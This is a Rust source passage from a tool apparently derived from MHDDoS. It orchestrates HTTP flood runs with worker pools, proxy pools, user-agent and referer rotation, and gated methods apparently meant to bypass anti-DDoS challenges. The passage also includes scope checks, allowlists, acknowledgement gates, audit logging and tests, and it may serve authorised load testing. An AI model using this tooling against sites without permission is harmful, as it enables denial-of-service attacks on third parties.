async fn run_l7_cli(args: L7CliArgs) -> Result<()> {
    let file_cfg = if let Some(path) = args.core.config.as_deref() {
        load_runtime_config(path)
            .with_context(|| format!("load runtime config {}", path.display()))?
            .l7
    } else {
        L7RuntimeConfig::default()
    };
    let mut merged = merge_l7_config(args, file_cfg)?;
    merged.run_id = generate_run_id();
    merged.scenario_id = merged.name.clone();
    let summary = execute_l7_run(&merged).await?;
    if merged.summary_json {
        println!("{}", serde_json::to_string(&summary)?);
    }
    if merged.summary_prometheus {
        print!("{}", format_run_summary_prometheus(&summary));
    }
    Ok(())
}

async fn execute_l7_run(merged: &EffectiveL7Config) -> Result<RunSummary> {
    info!(
        "run start run_id={} scenario_id={}",
        merged.run_id,
        merged.scenario_id.as_deref().unwrap_or("-")
    );
    enforce_safety_guards(merged).map_err(|e| anyhow::anyhow!(e))?;

    let l7_method = L7Method::from_str(&merged.method)
        .map_err(anyhow::Error::msg)
        .context("parse L7 method")?;

    #[cfg(feature = "challenge-bypass")]
    {
        use mhdos_rs::l7_bypass::{require_challenge_bypass_ack, require_killer_ack};
        match l7_method {
            L7Method::Bypass | L7Method::Dgb | L7Method::Cfb | L7Method::Bomb => {
                require_challenge_bypass_ack().map_err(|e| anyhow::anyhow!(e))?;
            }
            L7Method::Killer => {
                require_challenge_bypass_ack().map_err(|e| anyhow::anyhow!(e))?;
                require_killer_ack().map_err(|e| anyhow::anyhow!(e))?;
            }
            _ => {}
        }
    }

    let mut targets = if let Some(path) = merged.targets_file.as_deref() {
        let raw = fs::read_to_string(path).with_context(|| format!("read {}", path.display()))?;
        parse_targets_text_with_limit(&raw, merged.max_target_lines)
            .map_err(|e| anyhow::anyhow!(e))
            .with_context(|| format!("parse targets file {}", path.display()))?
    } else {
        Vec::new()
    };
    if let Some(url) = merged.url.as_deref() {
        targets.push(Url::parse(url).with_context(|| format!("parse URL {url}"))?);
    }
    if targets.is_empty() {
        anyhow::bail!("no targets loaded");
    }
    let cidr_allowlist = load_cidr_allowlist(merged.resolved_ip_allow_cidrs.as_ref())?;
    enforce_target_scope(
        &targets,
        allow_private_targets_enabled(merged),
        merged.strict_dns_scope,
        &cidr_allowlist,
    )
    .await
    .map_err(|e| anyhow::anyhow!(e))
    .context("validate target scope")?;
    if let Some(path) = merged.allowlist.as_deref() {
        let allowlist = Allowlist::from_file(path)
            .map_err(|e| anyhow::anyhow!(e))
            .with_context(|| format!("load allowlist {}", path.display()))?;
        allowlist
            .validate_targets(&targets)
            .map_err(|e| anyhow::anyhow!(e))
            .context("validate targets against allowlist")?;
    }

    let useragents = load_lines_or_embedded(
        merged.useragents_file.as_deref(),
        include_str!("../assets/useragents.txt"),
    )
    .context("load user agents")?;

    let referers = load_lines_or_embedded(
        merged.referers_file.as_deref(),
        include_str!("../assets/referers.txt"),
    )
    .context("load referers")?;

    let proxies = load_merged_proxy_pool(
        merged.proxy_file.as_deref(),
        merged.proxy_config.as_deref(),
        merged.insecure_tls,
    )
    .await
    .map_err(|e| anyhow::anyhow!(e))
    .context("load proxies (file and/or provider config)")?;

    let upload_body = merged
        .upload_body_bytes
        .map(|n| bytes::Bytes::from(vec![0_u8; n]));

    let cfg = L7Config {
        targets: targets.clone(),
        method: l7_method,
        workers: merged.workers,
        duration: Duration::from_secs(merged.duration_secs),
        rpc: merged.rpc,
        rps_cap: merged.rps_cap,
        insecure_tls: merged.insecure_tls,
        allow_slow_https: merged.allow_slow_https,
        mtls_cert_pem: if let Some(path) = merged.mtls_cert.as_deref() {
            Some(fs::read(path).with_context(|| format!("read mTLS cert {}", path.display()))?)
        } else {
            None
        },
        mtls_key_pem: if let Some(path) = merged.mtls_key.as_deref() {
            Some(fs::read(path).with_context(|| format!("read mTLS key {}", path.display()))?)
        } else {
            None
        },
        upload_body,
        useragents,
        referers,
        proxies,
        killer_fanout: merged.killer_fanout,
        bombardier_path: merged.bombardier_path.clone(),
        cfb_helper_path: merged.cfb_helper.clone(),
    };

    if let Some(path) = merged.audit_log.as_ref() {
        append_audit_log(path, merged)?;
    }

    if !merged.no_preflight {
        for p in run_preflight(&L7Config {
            targets: unique_targets(&cfg.targets),
            method: cfg.method,
            workers: 1,
            duration: Duration::from_secs(1),
            rpc: 1,
            rps_cap: None,
            insecure_tls: cfg.insecure_tls,
            allow_slow_https: cfg.allow_slow_https,
            mtls_cert_pem: cfg.mtls_cert_pem.clone(),
            mtls_key_pem: cfg.mtls_key_pem.clone(),
            upload_body: None,
            useragents: cfg.useragents.clone(),
            referers: cfg.referers.clone(),
            proxies: None,
            killer_fanout: cfg.killer_fanout,
            bombardier_path: cfg.bombardier_path.clone(),
            cfb_helper_path: cfg.cfb_helper_path.clone(),
        })
        .await
        {
            if let Some(code) = p.status {
                info!("preflight ok: {} status={}", p.url, code);
            } else {
                info!(
                    "preflight err: {} error={}",
                    p.url,
                    p.error.unwrap_or_else(|| "unknown".to_string())
                );
            }
        }
    }

    let stats = Arc::new(FloodStats::default());
    let running = Arc::new(AtomicBool::new(true));
    let r_sig = running.clone();
    tokio::spawn(async move {
        if tokio::signal::ctrl_c().await.is_ok() {
            r_sig.store(false, Ordering::Relaxed);
            info!("interrupt received, stopping workers");
        }
    });
    let running_stats = running.clone();
    let stats_for_print = stats.clone();
    let total = Duration::from_secs(merged.duration_secs);
    let interval_json = merged.interval_json;
    let run_id = merged.run_id.clone();
    let scenario_id = merged.scenario_id.clone();

    let stats_handle = tokio::spawn(async move {
        let start = tokio::time::Instant::now();
        let mut tick = interval(Duration::from_secs(1));
        tick.tick().await;
        while running_stats.load(Ordering::Relaxed) {
            let elapsed = start.elapsed();
            if elapsed >= total {
                break;
            }
            let (pps, bps) = stats_for_print.take_interval();
            let pct = (elapsed.as_secs_f64() / total.as_secs_f64().max(1.0)) * 100.0;
            if interval_json {
                let sample = IntervalSample {
                    schema_version: OUTPUT_SCHEMA_VERSION,
                    run_id: run_id.clone(),
                    scenario_id: scenario_id.clone(),
                    elapsed_ms: elapsed.as_millis(),
                    pps,
                    bps,
                    progress_percent: pct.min(100.0),
                };
                if let Ok(line) = serde_json::to_string(&sample) {
                    println!("{line}");
                }
            }
            info!(
                "run_id={} scenario_id={} PPS:{} BPS:{} / {:.1}% interval",
                run_id,
                scenario_id.as_deref().unwrap_or("-"),
                human_count(pps),
                human_bytes(bps, false),
                pct.min(100.0)
            );
            tick.tick().await;
        }
    });

    run_l7_flood(cfg, stats.clone(), running.clone())
        .await
        .map_err(|e| anyhow::anyhow!(e))?;

    let _ = stats_handle.await;

    info!(
        "run finished run_id={} scenario_id={}",
        merged.run_id,
        merged.scenario_id.as_deref().unwrap_or("-")
    );
    let total_req = stats.total_requests();
    let total_bytes = stats.total_bytes_out();
    let total_err = stats.total_errors();
    let statuses = stats.status_histogram();
    let percentiles = stats.percentiles();
    info!(
        "run_id={} scenario_id={} summary total_requests={} total_bytes={} total_errors={}",
        merged.run_id,
        merged.scenario_id.as_deref().unwrap_or("-"),
        human_count(total_req),
        human_bytes(total_bytes, false),
        human_count(total_err)
    );
    for (status, count) in &statuses {
        info!(
            "run_id={} scenario_id={} summary status {} -> {}",
            merged.run_id,
            merged.scenario_id.as_deref().unwrap_or("-"),
            status,
            human_count(*count)
        );
    }
    if let Some((p50, p95, p99)) = percentiles {
        info!(
            "run_id={} scenario_id={} summary latency_ms p50={} p95={} p99={}",
            merged.run_id,
            merged.scenario_id.as_deref().unwrap_or("-"),
            p50,
            p95,
            p99
        );
    }
    let dropped = stats.dropped_response_samples();
    if dropped > 0 {
        info!(
            "run_id={} scenario_id={} summary dropped_response_samples={} (stats queue overflow; status histogram and percentiles undercount)",
            merged.run_id,
            merged.scenario_id.as_deref().unwrap_or("-"),
            human_count(dropped)
        );
    }
    let (latency_p50_ms, latency_p95_ms, latency_p99_ms) =
        percentiles.map_or((None, None, None), |(a, b, c)| (Some(a), Some(b), Some(c)));
    Ok(RunSummary {
        schema_version: RUN_SUMMARY_SCHEMA_VERSION,
        run_id: merged.run_id.clone(),
        scenario_id: merged.scenario_id.clone(),
        name: merged.name.clone(),
        metrics_phase: "load",
        total_requests: total_req,
        total_bytes,
        total_errors: total_err,
        statuses,
        latency_p50_ms,
        latency_p95_ms,
        latency_p99_ms,
        dropped_response_samples: dropped,
    })
}

fn load_lines_or_embedded(
    path: Option<&std::path::Path>,
    fallback: &str,
) -> anyhow::Result<Vec<String>> {
    let text = if let Some(p) = path {
        fs::read_to_string(p).with_context(|| format!("read {}", p.display()))?
    } else {
        fallback.to_string()
    };
    let v: Vec<String> = text
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(String::from)
        .collect();
    if v.is_empty() {
        anyhow::bail!("no lines loaded");
    }
    Ok(v)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn parse_url(raw: &str) -> Url {
        Url::parse(raw).expect("parse url")
    }

    #[test]
    fn prometheus_export_includes_core_series() {
        let s = RunSummary {
            schema_version: RUN_SUMMARY_SCHEMA_VERSION,
            run_id: "run-a".to_string(),
            scenario_id: Some("scen-1".to_string()),
            name: None,
            metrics_phase: "load",
            total_requests: 10,
            total_bytes: 100,
            total_errors: 1,
            statuses: vec![(200, 9)],
            latency_p50_ms: Some(1),
            latency_p95_ms: Some(2),
            latency_p99_ms: Some(3),
            dropped_response_samples: 0,
        };
        let text = format_run_summary_prometheus(&s);
        assert!(text.contains("mhdos_l7_load_requests_total"));
        assert!(text.contains("mhdos_l7_load_responses_total"));
        assert!(text.contains("mhdos_l7_load_latency_ms"));
        assert!(text.contains("quantile=\"p50\""));
    }

    #[tokio::test]
    async fn validate_scope_blocks_dns_failure_when_strict() {
        let targets = vec![parse_url("https://blocked.test/")];
        let report = validate_target_scope(&targets, false, true, &[], |_host, _port| {
            Box::pin(async { Err("dns failed".to_string()) })
        })
        .await;
        assert!(!report.passed);
        assert_eq!(report.blocked.len(), 1);
        assert!(report.blocked[0].reason.contains("dns resolution failed"));
    }

    #[tokio::test]
    async fn validate_scope_handles_ipv4_ipv6_cidr_edges() {
        let cidrs = vec![
            "10.0.0.0/8".parse::<IpNet>().expect("ipv4 cidr"),
            "fd00::/8".parse::<IpNet>().expect("ipv6 cidr"),
        ];
        assert!(ip_allowed_by_cidrs("10.0.0.0".parse().expect("ip"), &cidrs));
        assert!(ip_allowed_by_cidrs(
            "10.255.255.255".parse().expect("ip"),
            &cidrs
        ));
        assert!(ip_allowed_by_cidrs("fd00::1".parse().expect("ip"), &cidrs));
        assert!(!ip_allowed_by_cidrs("fe80::1".parse().expect("ip"), &cidrs));

        let targets = vec![
            parse_url("https://mixed-ok.test/"),
            parse_url("https://mixed-block.test/"),
        ];
        let report = validate_target_scope(&targets, false, true, &cidrs, |host, _port| {
            Box::pin(async move {
                match host {
                    "mixed-ok.test" => Ok(vec![
                        "93.184.216.34".parse().expect("public ip"),
                        "10.10.10.10".parse().expect("allowlisted private"),
                    ]),
                    "mixed-block.test" => Ok(vec![
                        "2001:db8::1".parse().expect("public ipv6"),
                        "fc00::1".parse().expect("blocked private ipv6"),
                    ]),
                    _ => Ok(vec![]),
                }
            })
        })
        .await;
        assert!(!report.passed);
        assert_eq!(report.blocked.len(), 1);
        assert_eq!(report.blocked[0].target, "https://mixed-block.test/");
    }

    #[test]
    fn append_audit_log_rotates_and_replaces_backup() {
        let base = std::env::temp_dir().join(format!("audit-rotation-{}.jsonl", fastrand::u64(..)));
        let rotated = PathBuf::from(format!("{}.1", base.display()));

        fs::write(&base, "x".repeat(128)).expect("seed base");
        fs::write(&rotated, "old-backup").expect("seed rotated");

        let effective = EffectiveL7Config {
            audit_max_bytes: 32,
            run_id: "test-run".to_string(),
            scenario_id: Some("test-scenario".to_string()),
            ..Default::default()
        };

        append_audit_log(&base, &effective).expect("append with rotation");

        let new_base = fs::read_to_string(&base).expect("read base");
        let new_rotated = fs::read_to_string(&rotated).expect("read rotated");
        assert!(new_base.contains("\"run_id\":\"test-run\""));
        assert_eq!(new_rotated, "x".repeat(128));

        let _ = fs::remove_file(&base);
        let _ = fs::remove_file(&rotated);
    }
}
